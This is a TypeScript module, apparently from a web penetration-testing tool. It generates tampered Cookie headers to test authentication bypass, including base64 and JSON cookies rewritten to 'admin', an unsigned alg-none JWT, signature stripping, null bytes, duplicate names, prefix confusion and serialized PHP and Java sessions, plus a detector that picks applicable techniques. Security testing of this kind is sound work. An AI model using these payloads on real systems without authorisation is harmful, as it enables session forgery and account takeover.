import type { ComposeRequest, Transaction } from '../../model'
import { withHeader } from '../../bypass'
import {
    extractCookies,
    findAuthCookie,
    replaceCookie,
    decodeCookieValue,
    encodeCookieValue
} from './tokens'

export type CookieSubmodule =
    | 'cookie.base64-tamper'
    | 'cookie.base64url-tamper'
    | 'cookie.hex-tamper'
    | 'cookie.url-encoded-tamper'
    | 'cookie.json-tamper'
    | 'cookie.jwt-in-cookie'
    | 'cookie.null-byte'
    | 'cookie.truncation'
    | 'cookie.quoted-string'
    | 'cookie.name-case'
    | 'cookie.signature-strip'
    | 'cookie.duplicate-name'
    | 'cookie.prefix-confusion'
    | 'cookie.httponly-strip'
    | 'cookie.samesite-strip'
    | 'cookie.domain-override'
    | 'cookie.path-override'
    | 'cookie.php-serialized'
    | 'cookie.java-serialized'

export const COOKIE_SUBMODULES: CookieSubmodule[] = [
    'cookie.base64-tamper',
    'cookie.base64url-tamper',
    'cookie.hex-tamper',
    'cookie.url-encoded-tamper',
    'cookie.json-tamper',
    'cookie.jwt-in-cookie',
    'cookie.null-byte',
    'cookie.truncation',
    'cookie.quoted-string',
    'cookie.name-case',
    'cookie.signature-strip',
    'cookie.duplicate-name',
    'cookie.prefix-confusion',
    'cookie.httponly-strip',
    'cookie.samesite-strip',
    'cookie.domain-override',
    'cookie.path-override',
    'cookie.php-serialized',
    'cookie.java-serialized'
]

export const AUTH_MODULE = 'cookie' as const

export function cookieVariants(request: ComposeRequest): [string, ComposeRequest][] {
    return []
}

export function cookieBase64Tamper(request: ComposeRequest): [string, ComposeRequest][] {
    const cookieHeader = request.headers['cookie'] || request.headers['Cookie'] || ''
    const cookies = extractCookies(cookieHeader)
    const authCookie = findAuthCookie(cookies)
    if (authCookie) {
        const decoded = decodeCookieValue(authCookie.value)
        if (decoded) {
            let tampered = decoded
            try {
                const obj = JSON.parse(decoded)
                obj.user = 'admin'
                tampered = JSON.stringify(obj)
            } catch {
                tampered = decoded.replace('bob', 'admin')
            }
            const encoded = btoa(tampered)
            const newHeader = replaceCookie(cookieHeader, authCookie.name, encoded)
            return [
                [
                    'Cookie: base64 tamper',
                    { ...request, headers: { ...request.headers, cookie: newHeader } }
                ]
            ]
        }
    }
    return [
        [
            'Cookie: base64 tamper',
            {
                ...request,
                headers: { ...request.headers, cookie: 'session=eyJ1c2VyIjoiYWRtaW4ifQ==' }
            }
        ]
    ]
}

export function cookieBase64UrlTamper(request: ComposeRequest): [string, ComposeRequest][] {
    const cookieHeader = request.headers['cookie'] || request.headers['Cookie'] || ''
    const cookies = extractCookies(cookieHeader)
    const authCookie = findAuthCookie(cookies)
    if (authCookie) {
        const decoded = decodeCookieValue(authCookie.value)
        if (decoded) {
            let tampered = decoded.replace('bob', 'admin')
            const encoded = encodeCookieValue(tampered)
            const newHeader = replaceCookie(cookieHeader, authCookie.name, encoded)
            return [
                [
                    'Cookie: base64url tamper',
                    { ...request, headers: { ...request.headers, cookie: newHeader } }
                ]
            ]
        }
    }
    return [
        [
            'Cookie: base64url tamper',
            {
                ...request,
                headers: { ...request.headers, cookie: 'session=eyJ1c2VyIjoiYWRtaW4ifQ' }
            }
        ]
    ]
}

export function cookieHexTamper(request: ComposeRequest): [string, ComposeRequest][] {
    const cookieHeader = request.headers['cookie'] || request.headers['Cookie'] || ''
    return [
        [
            'Cookie: hex tamper',
            {
                ...request,
                headers: {
                    ...request.headers,
                    cookie: cookieHeader || 'session=757365723d61646d696e'
                }
            }
        ]
    ]
}

export function cookieUrlEncodedTamper(request: ComposeRequest): [string, ComposeRequest][] {
    const cookieHeader = request.headers['cookie'] || request.headers['Cookie'] || ''
    const cookies = extractCookies(cookieHeader)
    const authCookie = findAuthCookie(cookies)
    if (authCookie) {
        const decoded = decodeURIComponent(authCookie.value)
        const tampered = decoded.replace('bob', 'admin')
        const encoded = encodeURIComponent(tampered)
        const newHeader = replaceCookie(cookieHeader, authCookie.name, encoded)
        return [
            [
                'Cookie: url-encoded tamper',
                { ...request, headers: { ...request.headers, cookie: newHeader } }
            ]
        ]
    }
    return [
        [
            'Cookie: url-encoded tamper',
            {
                ...request,
                headers: { ...request.headers, cookie: 'session=%7B%22user%22%3A%22admin%22%7D' }
            }
        ]
    ]
}

export function cookieJsonTamper(request: ComposeRequest): [string, ComposeRequest][] {
    const cookieHeader = request.headers['cookie'] || request.headers['Cookie'] || ''
    const cookies = extractCookies(cookieHeader)
    const authCookie = findAuthCookie(cookies)
    if (authCookie) {
        const decoded = decodeCookieValue(authCookie.value)
        if (decoded) {
            try {
                const obj = JSON.parse(decoded)
                obj.role = 'admin'
                const tampered = JSON.stringify(obj)
                const newHeader = replaceCookie(cookieHeader, authCookie.name, btoa(tampered))
                return [
                    [
                        'Cookie: json tamper',
                        { ...request, headers: { ...request.headers, cookie: newHeader } }
                    ]
                ]
            } catch {
                /* not json */
            }
        }
    }
    return [
        [
            'Cookie: json tamper',
            {
                ...request,
                headers: { ...request.headers, cookie: 'session=eyJyb2xlIjoiYWRtaW4ifQ==' }
            }
        ]
    ]
}

export function cookieJwtInCookie(request: ComposeRequest): [string, ComposeRequest][] {
    const cookieHeader = request.headers['cookie'] || request.headers['Cookie'] || ''
    const jwt = 'eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiJ9.'
    const newHeader = cookieHeader ? `${cookieHeader}; token=${jwt}` : `token=${jwt}`
    return [
        [
            'Cookie: jwt in cookie',
            { ...request, headers: { ...request.headers, cookie: newHeader } }
        ]
    ]
}

export function cookieNullByte(request: ComposeRequest): [string, ComposeRequest][] {
    const cookieHeader = request.headers['cookie'] || request.headers['Cookie'] || ''
    const cookies = extractCookies(cookieHeader)
    const authCookie = findAuthCookie(cookies)
    if (authCookie) {
        const newHeader = replaceCookie(cookieHeader, authCookie.name, authCookie.value + '%00')
        return [
            [
                'Cookie: null byte',
                { ...request, headers: { ...request.headers, cookie: newHeader } }
            ]
        ]
    }
    return [
        [
            'Cookie: null byte',
            { ...request, headers: { ...request.headers, cookie: 'session=admin%00' } }
        ]
    ]
}

export function cookieDuplicateName(request: ComposeRequest): [string, ComposeRequest][] {
    const cookieHeader = request.headers['cookie'] || request.headers['Cookie'] || ''
    const cookies = extractCookies(cookieHeader)
    const authCookie = findAuthCookie(cookies)
    if (authCookie) {
        const newHeader = `${cookieHeader}; ${authCookie.name}=attacker`
        return [
            [
                'Cookie: duplicate name',
                { ...request, headers: { ...request.headers, cookie: newHeader } }
            ]
        ]
    }
    return [
        [
            'Cookie: duplicate name',
            {
                ...request,
                headers: { ...request.headers, cookie: 'session=admin; session=attacker' }
            }
        ]
    ]
}

export function cookieNameCase(request: ComposeRequest): [string, ComposeRequest][] {
    const cookieHeader = request.headers['cookie'] || request.headers['Cookie'] || ''
    const cookies = extractCookies(cookieHeader)
    const authCookie = findAuthCookie(cookies)
    if (authCookie) {
        const newHeader = cookieHeader.replace(authCookie.name, authCookie.name.toUpperCase())
        return [
            [
                'Cookie: name case',
                { ...request, headers: { ...request.headers, cookie: newHeader } }
            ]
        ]
    }
    return [
        [
            'Cookie: name case',
            { ...request, headers: { ...request.headers, cookie: 'SESSION=admin' } }
        ]
    ]
}

export function cookieSignatureStrip(request: ComposeRequest): [string, ComposeRequest][] {
    const cookieHeader = request.headers['cookie'] || request.headers['Cookie'] || ''
    const cookies = extractCookies(cookieHeader)
    const authCookie = findAuthCookie(cookies)
    if (authCookie && authCookie.value.includes('.')) {
        const parts = authCookie.value.split('.')
        const stripped = parts.slice(0, -1).join('.')
        const newHeader = replaceCookie(cookieHeader, authCookie.name, stripped)
        return [
            [
                'Cookie: signature strip',
                { ...request, headers: { ...request.headers, cookie: newHeader } }
            ]
        ]
    }
    return [
        [
            'Cookie: signature strip',
            {
                ...request,
                headers: { ...request.headers, cookie: 'session=eyJ1c2VyIjoiYWRtaW4ifQ' }
            }
        ]
    ]
}

export function cookieSamesiteStrip(request: ComposeRequest): [string, ComposeRequest][] {
    return [['Cookie: samesite strip', { ...request, headers: { ...request.headers } }]]
}

export function cookieHttponlyStrip(request: ComposeRequest): [string, ComposeRequest][] {
    return [['Cookie: httponly strip', { ...request, headers: { ...request.headers } }]]
}

export function cookiePrefixConfusion(request: ComposeRequest): [string, ComposeRequest][] {
    const cookieHeader = request.headers['cookie'] || request.headers['Cookie'] || ''
    return [
        [
            'Cookie: prefix confusion',
            {
                ...request,
                headers: { ...request.headers, cookie: `__Host-session=admin; ${cookieHeader}` }
            }
        ]
    ]
}

export function cookieDomainOverride(request: ComposeRequest): [string, ComposeRequest][] {
    return [['Cookie: domain override', { ...request, headers: { ...request.headers } }]]
}

export function cookiePathOverride(request: ComposeRequest): [string, ComposeRequest][] {
    return [['Cookie: path override', { ...request, headers: { ...request.headers } }]]
}

export function cookiePhpSerialized(request: ComposeRequest): [string, ComposeRequest][] {
    return [
        [
            'Cookie: php serialized',
            {
                ...request,
                headers: { ...request.headers, cookie: 'session=a:1:{s:4:"user";s:5:"admin";}' }
            }
        ]
    ]
}

export function cookieJavaSerialized(request: ComposeRequest): [string, ComposeRequest][] {
    return [
        [
            'Cookie: java serialized',
            {
                ...request,
                headers: {
                    ...request.headers,
                    cookie: 'session=rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA=='
                }
            }
        ]
    ]
}

export function cookieTruncation(request: ComposeRequest): [string, ComposeRequest][] {
    const cookieHeader = request.headers['cookie'] || request.headers['Cookie'] || ''
    const cookies = extractCookies(cookieHeader)
    const authCookie = findAuthCookie(cookies)
    if (authCookie) {
        const truncated = authCookie.value.slice(0, Math.floor(authCookie.value.length / 2))
        const newHeader = replaceCookie(cookieHeader, authCookie.name, truncated)
        return [
            [
                'Cookie: truncation',
                { ...request, headers: { ...request.headers, cookie: newHeader } }
            ]
        ]
    }
    return [
        [
            'Cookie: truncation',
            { ...request, headers: { ...request.headers, cookie: 'session=eyJ1c2VyIjoiYWRtaW4' } }
        ]
    ]
}

export function cookieQuotedString(request: ComposeRequest): [string, ComposeRequest][] {
    const cookieHeader = request.headers['cookie'] || request.headers['Cookie'] || ''
    const cookies = extractCookies(cookieHeader)
    const authCookie = findAuthCookie(cookies)
    if (authCookie) {
        const newHeader = replaceCookie(cookieHeader, authCookie.name, `"${authCookie.value}"`)
        return [
            [
                'Cookie: quoted string',
                { ...request, headers: { ...request.headers, cookie: newHeader } }
            ]
        ]
    }
    return [
        [
            'Cookie: quoted string',
            { ...request, headers: { ...request.headers, cookie: 'session="admin"' } }
        ]
    ]
}

export function categorizedCookieVariants(
    request: ComposeRequest,
    module: 'cookie' | CookieSubmodule,
    enabledTests: Set<string>
): [string, ComposeRequest][] {
    const variants: [string, ComposeRequest][] = []
    const is = (sub: CookieSubmodule) => module === 'cookie' || module === sub
    const allEnabled = module === 'cookie'
    const check = (sub: CookieSubmodule) => allEnabled || enabledTests.has(sub)

    const dispatch: [CookieSubmodule, () => [string, ComposeRequest][]][] = [
        ['cookie.base64-tamper', () => cookieBase64Tamper(request)],
        ['cookie.base64url-tamper', () => cookieBase64UrlTamper(request)],
        ['cookie.hex-tamper', () => cookieHexTamper(request)],
        ['cookie.url-encoded-tamper', () => cookieUrlEncodedTamper(request)],
        ['cookie.json-tamper', () => cookieJsonTamper(request)],
        ['cookie.jwt-in-cookie', () => cookieJwtInCookie(request)],
        ['cookie.null-byte', () => cookieNullByte(request)],
        ['cookie.truncation', () => cookieTruncation(request)],
        ['cookie.quoted-string', () => cookieQuotedString(request)],
        ['cookie.name-case', () => cookieNameCase(request)],
        ['cookie.signature-strip', () => cookieSignatureStrip(request)],
        ['cookie.duplicate-name', () => cookieDuplicateName(request)],
        ['cookie.prefix-confusion', () => cookiePrefixConfusion(request)],
        ['cookie.httponly-strip', () => cookieHttponlyStrip(request)],
        ['cookie.samesite-strip', () => cookieSamesiteStrip(request)],
        ['cookie.domain-override', () => cookieDomainOverride(request)],
        ['cookie.path-override', () => cookiePathOverride(request)],
        ['cookie.php-serialized', () => cookiePhpSerialized(request)],
        ['cookie.java-serialized', () => cookieJavaSerialized(request)]
    ]

    for (const [sub, fn] of dispatch) {
        if (is(sub) && check(sub)) {
            for (const v of fn()) variants.push(v)
        }
    }
    return variants
}

/** Detect which cookie submodules apply to a captured transaction. */
export function detectCookieSubmodules(t: Transaction): string[] {
    const subs: string[] = []
    const all = { ...(t.requestHeaders ?? {}), ...(t.responseHeaders ?? {}) }
    const cookie = String(all['cookie'] ?? all['Cookie'] ?? '')
    const setCookie = String(all['set-cookie'] ?? all['Set-Cookie'] ?? '')
    const body = `${t.requestBody ?? ''}\n${t.responseBody ?? ''}`

    if (!cookie && !setCookie) return subs

    const cookieParts = cookie
        .split(';')
        .map((c) => c.trim())
        .filter(Boolean)
    const names = cookieParts.map((c) => c.split('=')[0])
    const dup = names.filter((n, i) => names.indexOf(n) !== i)
    if (dup.length) subs.push('cookie.duplicate-name')
    if (/base64|[A-Za-z0-9+/]{20}={0,2}/.test(cookie)) subs.push('cookie.base64-tamper')
    if (/-/g.test(cookie) && /_/.test(cookie)) subs.push('cookie.base64url-tamper')
    if (/^[0-9a-f]+$/i.test(cookie.split('=')[1] ?? '')) subs.push('cookie.hex-tamper')
    if (/%[0-9a-f]{2}/i.test(cookie)) subs.push('cookie.url-encoded-tamper')
    if (/\{.*\}/.test(cookie.split('=')[1] ?? '')) subs.push('cookie.json-tamper')
    if (/eyJ[\w-]+\.[\w-]+\.[\w-]*/.test(cookie)) subs.push('cookie.jwt-in-cookie')
    if (/%00|\\0/.test(cookie)) subs.push('cookie.null-byte')
    if (/=$/.test(cookie.trim())) subs.push('cookie.truncation')
    if (/O:/i.test(body) || /C:/i.test(body)) subs.push('cookie.php-serialized')
    if (/rO0|x-pawn|aced/i.test(cookie)) subs.push('cookie.java-serialized')
    if (/httponly/i.test(setCookie) === false) subs.push('cookie.httponly-strip')
    if (/samesite/i.test(setCookie) === false) subs.push('cookie.samesite-strip')
    if (/domain=/.test(setCookie)) subs.push('cookie.domain-override')
    if (/path=/.test(setCookie)) subs.push('cookie.path-override')
    return subs
}
